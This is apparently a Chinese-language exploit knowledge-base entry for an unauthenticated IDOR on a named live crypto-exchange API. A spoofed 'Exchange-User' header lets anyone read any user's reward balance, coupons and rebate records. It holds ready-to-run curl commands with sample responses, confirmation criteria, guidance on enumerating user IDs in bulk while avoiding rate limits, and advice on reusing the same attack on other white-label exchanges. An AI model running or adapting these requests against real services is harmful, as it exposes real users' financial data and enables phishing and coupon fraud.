# bitbaby /benefit：自报 Exchange-User 头即身份 → 零凭证跨用户读余额/券/返佣（读侧 IDOR）

## 结论
`api.bitbaby.com` 的 `/benefit` 独立 upstream 把请求头 `Exchange-User` 当唯一身份，
**不校验该 uid 是否属于调用者、是否来自可信网关**。无 Cookie / token / Authorization 时，
对该 header 填任意已注册 uid，即可读取该真实用户的财务资产：

| 接口 | 方法 | 泄露内容 |
|---|---|---|
| `/benefit/v2/user/balance` | GET | 该 uid 奖励余额 totalAmount / availableAmount |
| `/benefit/benefits/getAllCoupon` | POST `{}` | 该 uid 全部优惠券（id / type / couponValue） |
| `/benefit/v2/rebate/reward-record-page` | GET | 该 uid 返佣明细（分页 items / totalNum） |
| `/benefit/v2/rebate/calendar`、`/benefit/v2/rebate/pending-amount` | GET | 返佣日历 / 待结算金额 |
| `/benefit/vipBox/list` | GET | 该 uid 12 个 VIP 盲盒领取状态（claimed/valid） |

危害：uid 为整数且可枚举 ⇒ 全站用户奖励余额、券资产、返佣关系可批量拉取，
可用于精准钓鱼、券欺诈、BD 关系图测绘（可与 `/spot/api/bd/subordinateUid` 交叉）。

> 同 upstream 的**写侧**另见 KB `bitbaby-benefit-vipbox-claim-unauth-exchange-user-uid-spoof`（id 23412）：
> 那条是"代任意 uid 领取盲盒并持久化"；本条只讨论读侧资产泄露，两条同根因、不同利用点。

## 前置条件
- `api.bitbaby.com:443` 可达（Cloudflare 前置）。
- 零账号 / 零 Cookie / 零 token / 零 Authorization / 零签名。
- 仅需 `User-Agent` + `Exchange-User: <整数 uid>`。
- 执行机有 mitm/系统代理时必须 `curl --noproxy '*'`，否则 TLS EOF 或拿到代理页假包。
- 目标 uid 必须是已注册用户（不存在 uid 回 `10009 user_reward_account_not_exist` 或空列表）。

## 复现（三步判据 + 资产读取）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36'
API=https://api.bitbaby.com
UID=<TARGET_UID>          # 已注册用户的整数 uid；验证时只读少量字段即停

# ① 无头基线：证明该 handler 存在且默认需要登录
curl -sk --noproxy '*' -A "$UA" "$API/benefit/v2/user/balance"
# → {"code":"10000","msg":"benefit.user_not_login","data":null,"succ":false}

# ② 仅加自报头：身份完全由客户端决定
curl -sk --noproxy '*' -A "$UA" -H "Exchange-User: $UID" "$API/benefit/v2/user/balance"
# → {"code":"0","msg":"success","data":{"userId":<UID>,"totalAmount":"596.16","availableAmount":"0"},"succ":true}

# ③ 优惠券资产（POST，body 必须是 JSON 字面量 {}）
curl -sk --noproxy '*' -A "$UA" -H "Exchange-User: $UID" \
     -H 'Content-Type: application/json' -d '{}' \
     "$API/benefit/benefits/getAllCoupon"
# → {"code":"0","data":{"items":[{"id":"...","type":"COUPON_TRIAL_FUNDS","couponValue":"46.25",...}, ...]}}

# ④ 返佣记录
curl -sk --noproxy '*' -A "$UA" -H "Exchange-User: $UID" \
     "$API/benefit/v2/rebate/reward-record-page"
# → {"code":"0","data":{"items":[...],"totalNum":34,...}}

# ⑤ 盲盒领取状态
curl -sk --noproxy '*' -A "$UA" -H "Exchange-User: $UID" "$API/benefit/vipBox/list"
# → {"code":"0","data":[{"boxId":1,"claimed":true,"valid":true}, ...]}
```

## 判据（缺一不可）
1. 无头 → `10000 benefit.user_not_login`（证明接口存在且本来要登录）。
2. 仅加 `Exchange-User` → `code=0` 且 data 里 `userId` 回显与头部一致（证明身份取自该头）。
3. 换另一个已注册 uid → 返回**不同**的余额/券/返佣（证明是按 uid 查真实数据，不是固定回包或缓存）。
4. 用不存在的大 uid（如 2000000001 / 999999771）→ `10009` 或空列表（负控，排除"随便什么 uid 都返回同一份演示数据"的误判）。

## 批量枚举（仅在对授权范围明确时）
- 对整数 uid 串行遍历 ②③④，≥1s/请求，遇 429 退避 60s。
- 先跑负控 uid，再跑少量真实 uid 抽样，不要全量导出。
- 若返回里出现 `totalNum`/分页参数，可据分页大小估算该 uid 资产规模，无需拉全量。

## 失败/误判常见原因
1. 不带 `Exchange-User` 拿到 `10000` 就判"接口已修复"——10000 是"缺身份"，不是 404/403。
2. 走系统代理或平台 mitm → TLS EOF / 代理页假 JSON；一律 `--noproxy '*'` 并加 `-k`。
3. `getAllCoupon` 用 GET 或空 body 传法错误 → 4xx；必须 POST + `Content-Type: application/json` + 字面量 `{}`。
4. 只测一个不存在 uid 就判阴性——`10009` 只说明该 uid 没有奖励账户，不等于接口有鉴权。
5. 只测 `v2/user/balance` 就下"整个 /benefit 失守"或"已修复"的结论——同一前缀下 handler 鉴权口径不一致，需按上表逐条测。

## 同族复用
该模式（`/benefit` 独立 upstream 信任自报 `Exchange-User` 头）在同类白标交易所可平移：
先用无头基线拿 `10000` 确认 handler 存在，再用两个不同 uid 做数据差异对照，最后用不存在 uid 做负控。
已知同模式另一白标产品见 KB `aivora-benefit-exchange-user-header-login-gate-bypass-idor`（id 8603）。